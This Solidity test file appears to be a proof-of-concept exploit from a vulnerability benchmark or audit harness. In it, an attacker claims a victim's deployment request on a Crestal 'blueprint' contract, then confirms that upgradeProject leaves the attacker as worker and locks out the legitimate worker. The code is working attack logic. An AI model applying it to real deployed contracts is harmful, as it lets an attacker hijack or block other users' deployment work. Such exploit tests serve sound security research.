// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L15_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant LEGIT_WORKER = address(0xC0FFEE);
    address internal constant ATTACKER = address(0xBAD);

    function _createRequest(bytes32 pid, address user) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "eyJ0eXBlIjoiREEifQ==",
            "https://app.crestal.network"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");

        bytes32 req1 = _createRequest(pid1, VICTIM);
        bytes32 req2 = _createRequest(pid2, VICTIM);

        bytes memory claim1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid1, req1
        );
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), claim1);
        assertTrue(okBefore, "legit worker should claim fresh request before attack");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        vm.prank(VICTIM);
        blueprint.upgradeProject(pid2);

        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, ATTACKER, "upgradeProject must not clear deployWorkerAddr");

        bytes memory claim2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid2, req2
        );
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), claim2);
        assertFalse(okAfter, "legit worker blocked after attacker claim");
    }
}
